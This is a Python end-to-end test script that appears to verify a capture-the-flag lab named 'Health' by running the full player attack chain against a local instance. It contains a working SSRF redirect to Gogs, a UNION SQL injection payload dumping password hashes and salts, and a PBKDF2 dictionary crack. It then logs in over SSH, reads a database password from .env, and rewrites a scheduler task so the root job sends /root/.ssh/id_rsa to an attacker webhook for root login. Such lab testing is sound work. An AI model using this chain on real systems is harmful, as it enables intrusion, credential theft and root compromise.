#!/usr/bin/env python3
"""Player-side Health exploit E2E: redirect SSRF, Gogs SQLi, SSH and root scheduler."""
from __future__ import annotations

import hashlib
import json
import os
import re
import shlex
import subprocess
import tempfile
import time
from pathlib import Path
from urllib.error import HTTPError
from urllib.parse import quote, urlencode, urlsplit
from urllib.request import Request, build_opener, HTTPCookieProcessor, HTTPRedirectHandler
import http.cookiejar

ROOT = Path(__file__).resolve().parents[3]
BASE = os.environ.get("HEALTH_BASE_URL", "http://127.0.0.1:18000")
RECEIVER_LOG = Path(os.environ.get("HEALTH_RECEIVER_LOG", "/tmp/health-receiver.jsonl"))
MANIFEST = json.loads((ROOT / "labs/health/flags/releases/0.1.0.json").read_text())
EXPECTED = MANIFEST["flags"]
HEADERS = {}
SSH_PORT = os.environ.get("HEALTH_SSH_PORT", "12222")
STAGE = os.environ.get("HEALTH_STAGE", "root").lower()
if STAGE not in {"web", "user", "root"}:
    raise SystemExit("HEALTH_STAGE must be web, user or root")

class NoRedirect(HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None

class Client:
    def __init__(self):
        self.opener = build_opener(HTTPCookieProcessor(http.cookiejar.CookieJar()), NoRedirect())

    def request(self, path: str, data: dict | None = None):
        body = urlencode(data).encode() if data is not None else None
        headers = dict(HEADERS)
        if body is not None:
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        req = Request(BASE + path, data=body, headers=headers)
        try:
            with self.opener.open(req, timeout=25) as response:
                return response.status, response.read().decode("utf-8", "replace")
        except HTTPError as error:
            if error.code in (301, 302, 303, 307, 308):
                parsed = urlsplit(error.headers.get("Location", ""))
                if parsed.hostname in ("health.test", "127.0.0.1", None):
                    next_path = parsed.path or "/"
                    if parsed.query:
                        next_path += "?" + parsed.query
                    return self.request(next_path)
            return error.code, error.read().decode("utf-8", "replace")

def csrf(html: str) -> str:
    match = re.search(r'name="_token" value="([^"]+)"', html)
    if not match:
        raise AssertionError("missing Laravel CSRF token")
    return match.group(1)

def home(client: Client) -> str:
    status, body = client.request("/")
    assert status == 200 and "HTTP Monitoring Tool" in body
    return body

def callbacks() -> list[dict]:
    if not RECEIVER_LOG.exists():
        return []
    result = []
    for line in RECEIVER_LOG.read_text(encoding="utf-8").splitlines():
        try:
            result.append(json.loads(line))
        except json.JSONDecodeError:
            continue
    return result

def wait_callback(start_count: int, predicate, timeout: int = 20) -> dict:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        current = callbacks()
        for item in current[start_count:]:
            if predicate(item):
                return item
        time.sleep(0.5)
    raise AssertionError("expected webhook callback was not received")

def ssh(password: str, remote: str, *, key: str | None = None, timeout: int = 25) -> str:
    command = ["ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
               "-o", "LogLevel=ERROR", "-p", SSH_PORT]
    if key:
        command += ["-i", key, "-o", "IdentitiesOnly=yes"]
    command += ["susanne@127.0.0.1" if not key else "root@127.0.0.1", remote]
    if password:
        command = ["sshpass", "-p", password] + command
    result = subprocess.run(command, text=True, capture_output=True, timeout=timeout)
    if result.returncode != 0:
        raise AssertionError("SSH command failed: " + result.stderr[-1200:])
    return result.stdout.strip()

def main() -> None:
    client = Client()
    callback_count = len(callbacks())

    # Send the normal Webhook Test request to an attacker-controlled redirector.
    # The redirect destination is the target's loopback-only Gogs search API.
    columns = ["1", "2", "description||':'||passwd||':'||salt"]
    columns += [str(index) for index in range(4, 28)]
    injection = "')/**/union/**/all/**/select/**/" + ",".join(columns) + "/**/from/**/user--/**/-"
    gogs_url = "http://127.0.0.1:3000/api/v1/users/search?q=" + quote(injection, safe="")
    redirect_url = "http://host.docker.internal:18080/redirect?" + urlencode({"to": gogs_url})

    _, page = 200, home(client)
    _, response = client.request("/webhook", {
        "_token": csrf(page),
        "webhookUrl": "http://host.docker.internal:18080/webhook",
        "monitoredUrl": redirect_url,
        "frequency": "*/5 * * * *",
        "onlyError": "0",
        "action": "Test",
    })
    assert "The host is healthy!" in response, "redirect-based Webhook Test did not succeed"

    callback = wait_callback(callback_count, lambda item: "body" in item and "username" in item["body"])
    api = json.loads(callback["body"])
    values = [item.get("username", "") for item in api.get("data", [])]
    record = next((value for value in values if value.startswith(EXPECTED["web"] + ":")), "")
    if not record:
        raise AssertionError("Gogs UNION SQLi did not return the seeded profile data")

    parts = record.split(":")
    if len(parts) != 3:
        raise AssertionError("Gogs SQLi response did not contain the expected hash fields")
    web_flag, password_hash, salt = parts
    assert web_flag == EXPECTED["web"], "Web Flag from the Gogs profile did not match this image release"
    if STAGE == "web":
        print("PASS: Web Challenge stopped after the Gogs profile Flag")
        return


    # Verify the real Gogs PBKDF2-HMAC-SHA256 password derivation against a small
    # deterministic wordlist. This is a player-side dictionary crack, not a target shortcut.
    wordlist = (ROOT / "labs/health/tests/wordlist.txt").read_text().splitlines()
    password = next((candidate for candidate in wordlist
                     if hashlib.pbkdf2_hmac("sha256", candidate.encode(), salt.encode(), 10000, 50).hex() == password_hash), None)
    if not password:
        raise AssertionError("could not crack the Gogs PBKDF2 hash with the test wordlist")

    user_flag = ssh(password, "cat /home/susanne/user.txt")
    assert user_flag == EXPECTED["user"], "SSH user Flag did not match this image release"
    ssh(password, "test ! -r /root/root.txt && test ! -r /root/.ssh/id_rsa && test ! -r /opt/health/flags/web.txt && test ! -r /opt/health/flags/user.txt && test ! -r /opt/health/flags/root.txt")
    if STAGE == "user":
        print("PASS: User Challenge stopped after Web + SSH User Flags; root Flag and root SSH key remain unreadable")
        return

    # Create a legitimate monitoring task, then alter only that persisted row
    # over the SSH user's database credentials, as in the original attack path.
    _, page = 200, home(client)
    _, details = client.request("/webhook", {
        "_token": csrf(page),
        "webhookUrl": "http://host.docker.internal:18080/root",
        "monitoredUrl": "http://host.docker.internal:18080/monitored",
        "frequency": "* * * * *",
        "onlyError": "0",
        "action": "Create",
    })
    task_match = re.search(r'<dd class="mono">([0-9a-f-]{36})</dd>', details)
    if not task_match:
        raise AssertionError("could not create a normal scheduled monitoring task")
    task_id = task_match.group(1)

    root_callback_start = len(callbacks())
    sql = ("UPDATE tasks SET webhookUrl='http://host.docker.internal:18080/root', "
           "monitoredUrl='/root/.ssh/id_rsa', onlyError=0, frequency='* * * * *' "
           f"WHERE id='{task_id}';")
    remote = ("DBPASS=$(sed -n 's/^DB_PASSWORD=//p' /var/www/health/.env); "
              "mariadb -h127.0.0.1 -ularavel -p\"$DBPASS\" laravel -e " + shlex.quote(sql))
    ssh(password, remote)

    # The root-owned scheduler must fetch the local key and deliver it through
    # the configured webhook. The test only observes the public callback.
    root_callback = wait_callback(
        root_callback_start,
        lambda item: "BEGIN OPENSSH PRIVATE KEY" in item.get("body", "")
                     or "BEGIN RSA PRIVATE KEY" in item.get("body", ""),
        timeout=100,
    )
    private_key = root_callback["body"]
    with tempfile.NamedTemporaryFile("w", encoding="utf-8", delete=False) as handle:
        handle.write(private_key)
        key_path = handle.name
    os.chmod(key_path, 0o600)
    try:
        root_result = subprocess.run(
            ["ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
             "-o", "LogLevel=ERROR", "-o", "IdentitiesOnly=yes", "-i", key_path,
             "-p", SSH_PORT, "root@127.0.0.1", "id -u && cat /root/root.txt"],
            text=True, capture_output=True, timeout=25,
        )
        if root_result.returncode != 0:
            raise AssertionError("root SSH login with the retrieved key failed: " + root_result.stderr[-1200:])
        lines = root_result.stdout.strip().splitlines()
        assert lines and lines[0] == "0", "retrieved key did not grant root SSH access"
        assert lines[-1] == EXPECTED["root"], "Root Flag did not match this image release"
    finally:
        os.unlink(key_path)

    print("PASS: redirect SSRF -> Gogs SQLi -> PBKDF2 dictionary crack -> SSH User -> DB task update -> root scheduler file read -> SSH Root")
    print("PASS: Root Challenge completed the cumulative Web + User + Root path")
    print("PASS: all three player-retrieved Flags match the immutable image release")

if __name__ == "__main__":
    main()
